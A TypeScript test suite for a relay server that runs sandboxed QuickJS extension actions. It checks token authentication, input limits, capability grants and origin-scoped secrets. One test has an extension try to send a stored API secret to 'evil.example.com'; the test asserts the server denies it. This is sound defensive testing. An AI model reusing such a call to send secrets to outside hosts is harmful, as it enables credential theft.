import { expect } from "bun:test";
import { it } from "@codecast/effect-kit/effect/testing";
import type { RunnerFetch, RunResult } from "@codecast/ext-runner/effect";
import * as Effect from "effect/Effect";
import { readConfig } from "./config";
import { EXT_RUN_PATH, EXT_RUN_PURPOSE } from "./ext-runner-route";
import { startRelayServer } from "./server";
import { mintTestToken, signTestPayload } from "../test/mint-token";

const SLOW = 20_000;
const key = Buffer.alloc(32, 71);
const config = readConfig({
  RELAY_PORT: "0",
  RELAY_AUDIENCE: "cell-A",
  RELAY_HMAC_KEY: key.toString("base64url"),
  RELAY_DRAIN_MS: "200",
});

function extRunToken(
  overrides: Record<string, unknown> = {},
  signingKey: Uint8Array = key,
) {
  const now = Date.now();
  const claims = {
    purpose: EXT_RUN_PURPOSE,
    audience: "cell-A",
    extension_id: "ext-test",
    issued_at_ms: now,
    expires_at_ms: now + 60_000,
    ...overrides,
  };
  return signTestPayload(
    signingKey,
    Buffer.from(JSON.stringify(claims)).toString("base64url"),
  );
}

function runBody(overrides: Record<string, unknown> = {}) {
  return {
    extensionId: "ext-test",
    source: `extension.action("go", (ctx, payload) => { ctx.log("hello " + payload.who); return { doubled: payload.n * 2 }; })`,
    entry: { kind: "action", name: "go" },
    payload: { who: "relay", n: 21 },
    grants: [],
    caller: { read: [], write: [] },
    limits: { cpuTimeoutMs: 2_000 },
    ...overrides,
  };
}

function recordingFetch() {
  const calls: { url: string; headers: Record<string, string> }[] = [];
  const fetch: RunnerFetch = async (url, init) => {
    calls.push({ url, headers: init.headers });
    return new Response(JSON.stringify({ ok: true }), { status: 200 });
  };
  return { calls, fetch };
}

const startRelay = (fetchAdapter?: RunnerFetch) =>
  Effect.acquireRelease(
    Effect.sync(() =>
      startRelayServer(config, {
        extRunAdapters: {
          ...(fetchAdapter ? { fetch: fetchAdapter } : {}),
          lookup: async () => ["93.184.216.34"],
        },
      }),
    ),
    (server) => Effect.promise(server.stop),
  );

const post = (base: URL, body: unknown, token: string | null = extRunToken()) =>
  Effect.promise(async () => {
    const response = await fetch(new URL(EXT_RUN_PATH, base), {
      method: "POST",
      headers: {
        "content-type": "application/json",
        ...(token === null ? {} : { authorization: `Bearer ${token}` }),
      },
      body: JSON.stringify(body),
    });
    return { status: response.status, json: (await response.json()) as any };
  });

it.effect(
  "runs an HMAC-authenticated QuickJS action and returns its value and logs",
  () =>
    Effect.gen(function* () {
      const relay = yield* startRelay();
      const res = yield* post(relay.url, runBody());
      expect(res.status).toBe(200);
      const result = res.json as RunResult;
      expect(result.phase).toBe("completed");
      expect(result.value).toEqual({ doubled: 42 });
      expect(result.logs).toEqual(["hello relay"]);
    }),
  SLOW,
);

it.effect(
  "refuses a missing, forged, expired, foreign or session relay token",
  () =>
    Effect.gen(function* () {
      const relay = yield* startRelay();
      const now = Date.now();
      const sessionToken = mintTestToken(key, {
        v: 1,
        audience: "cell-A",
        subject: { kind: "user", id: "user-A" },
        issued_at_ms: now,
        grant_seq: 1,
        expires_at_ms: now + 30_000,
        grants: [{ kind: "session", id: "session-A", publish: [] }],
      });
      const cases: [string | null, string][] = [
        [null, "missing bearer token"],
        [extRunToken({}, Buffer.alloc(32, 72)), "invalid token"],
        [sessionToken, "wrong token purpose"],
        [extRunToken({ purpose: "relay" }), "wrong token purpose"],
        [extRunToken({ audience: "cell-B" }), "wrong token audience"],
        [
          extRunToken({ issued_at_ms: now - 120_000, expires_at_ms: now - 1 }),
          "token expired",
        ],
        [
          extRunToken({ expires_at_ms: now + 60 * 60_000 }),
          "invalid token lifetime",
        ],
      ];
      for (const [token, error] of cases) {
        const res = yield* post(relay.url, runBody(), token);
        expect(res.status).toBe(401);
        expect(res.json).toEqual({ error });
      }
      const otherExtension = yield* post(
        relay.url,
        runBody(),
        extRunToken({ extension_id: "ext-other" }),
      );
      expect(otherExtension.status).toBe(403);
    }),
  SLOW,
);

it.effect(
  "validates the body strictly and clamps limits to the runner ceilings",
  () =>
    Effect.gen(function* () {
      const relay = yield* startRelay();
      const unknownField = yield* post(relay.url, runBody({ extra: 1 }));
      expect(unknownField).toEqual({
        status: 400,
        json: { error: "unknown field extra" },
      });
      const badLimit = yield* post(
        relay.url,
        runBody({ limits: { maxForks: 2 } }),
      );
      expect(badLimit.status).toBe(400);
      const oversized = yield* post(
        relay.url,
        runBody({ payload: "x".repeat(3 * 1024 * 1024) }),
      );
      expect(oversized.status).toBe(413);
      const clamped = yield* post(
        relay.url,
        runBody({
          source: `extension.action("go", () => { while (true) {} })`,
          limits: { cpuTimeoutMs: 200, wallTimeoutMs: 10_000_000 },
        }),
      );
      expect(clamped.status).toBe(200);
      expect(clamped.json.phase).toBe("timed_out");
    }),
  SLOW,
);

it.effect(
  "denies a call the grants do not hold",
  () =>
    Effect.gen(function* () {
      const relay = yield* startRelay(recordingFetch().fetch);
      const res = yield* post(
        relay.url,
        runBody({
          source: `extension.action("go", (ctx) => ctx.net.fetch("https://api.linear.app/graphql"))`,
        }),
      );
      expect(res.status).toBe(200);
      expect(res.json.phase).toBe("capability_denied");
      expect(res.json.missingCapability).toBe("net:https://api.linear.app");
    }),
  SLOW,
);

it.effect(
  "attaches a run's secret only to its own origin",
  () =>
    Effect.gen(function* () {
      const fake = recordingFetch();
      const relay = yield* startRelay(fake.fetch);
      const secrets = {
        LINEAR_KEY: {
          value: "lin_secret_value",
          origin: "https://api.linear.app",
        },
      };
      const matching = yield* post(
        relay.url,
        runBody({
          source: `extension.action("go", (ctx) => ctx.net.fetch("https://api.linear.app/graphql", { method: "POST", body: "{}", secret: { name: "LINEAR_KEY", prefix: "Bearer " } }))`,
          grants: ["net:https://api.linear.app", "secret:LINEAR_KEY"],
          secrets,
        }),
      );
      expect(matching.json.phase).toBe("completed");
      expect(fake.calls).toHaveLength(1);
      expect(fake.calls[0]?.headers.authorization).toBe(
        "Bearer lin_secret_value",
      );
      expect(JSON.stringify(matching.json)).not.toContain("lin_secret_value");
      const crossOrigin = yield* post(
        relay.url,
        runBody({
          source: `extension.action("go", (ctx) => ctx.net.fetch("https://evil.example.com/", { secret: { name: "LINEAR_KEY" } }))`,
          grants: ["net:https://evil.example.com", "secret:LINEAR_KEY"],
          secrets,
        }),
      );
      expect(crossOrigin.json.phase).toBe("capability_denied");
      expect(crossOrigin.json.missingCapability).toBe("secret:LINEAR_KEY");
      expect(fake.calls).toHaveLength(1);
    }),
  SLOW,
);

it.effect(
  "stopping the relay cancels runs in flight and refuses new ones",
  () =>
    Effect.gen(function* () {
      const relay = startRelayServer(config);
      const pending = fetch(new URL(EXT_RUN_PATH, relay.url), {
        method: "POST",
        headers: { authorization: `Bearer ${extRunToken()}` },
        body: JSON.stringify(
          runBody({
            source: `extension.action("go", () => new Promise(() => {}))`,
            limits: { cpuTimeoutMs: 2_000, wallTimeoutMs: 60_000 },
          }),
        ),
      }).then(async (response) => (await response.json()) as RunResult);
      yield* Effect.promise(() => Bun.sleep(500));
      const started = performance.now();
      yield* Effect.promise(relay.stop);
      expect(performance.now() - started).toBeLessThan(5_000);
      const result = yield* Effect.promise(() => pending);
      expect(result.phase).toBe("cancelled");
    }),
  SLOW,
);
